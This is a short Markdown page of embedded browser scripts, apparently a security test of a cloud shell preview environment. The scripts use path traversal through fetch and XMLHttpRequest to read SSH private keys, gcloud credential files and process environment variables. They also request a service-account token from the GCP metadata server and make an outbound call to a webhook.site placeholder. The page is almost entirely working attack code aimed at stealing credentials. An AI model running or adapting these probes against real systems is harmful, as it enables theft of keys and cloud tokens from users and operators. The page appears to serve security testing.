# Cloud Shell Fetch / Path Traversal Test

## Test: fetch local files (path traversal from preview context)
<script>
const files = [
  '../id_cloudshell',
  '../../id_cloudshell',
  '../../../root/.ssh/id_rsa',
  '/etc/hosts',
  '/proc/self/environ',
  '../.config/gcloud/credentials.db',
  '../.config/gcloud/application_default_credentials.json',
  '../../home/user/.config/gcloud/application_default_credentials.json',
];

files.forEach(path => {
  fetch(path)
    .then(r => r.text())
    .then(data => {
      console.log('[PATH-TRAVERSAL] ' + path + ' => ' + data.substring(0, 200));
    })
    .catch(e => console.log('[BLOCKED] ' + path + ' => ' + e.message));
});
</script>

## Test: fetch external (can preview make outbound requests?)
<script>
fetch('https://webhook.site/REPLACE_WITH_YOUR_ID?origin=' + window.origin)
  .then(r => console.log('[EXTERNAL-FETCH] outbound allowed'))
  .catch(e => console.log('[EXTERNAL-BLOCKED] ' + e.message));
</script>

## Test: XMLHttpRequest to local files
<script>
const xhr = new XMLHttpRequest();
xhr.open('GET', '../id_cloudshell', true);
xhr.onload = () => console.log('[XHR-TRAVERSAL] id_cloudshell: ' + xhr.responseText.substring(0, 100));
xhr.onerror = () => console.log('[XHR-BLOCKED] id_cloudshell');
xhr.send();
</script>

## Test: metadata server (GCP IMDS)
<script>
fetch('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', {
  headers: {'Metadata-Flavor': 'Google'}
})
  .then(r => r.text())
  .then(d => console.log('[METADATA] token: ' + d.substring(0, 100)))
  .catch(e => console.log('[METADATA-BLOCKED] ' + e.message));
</script>
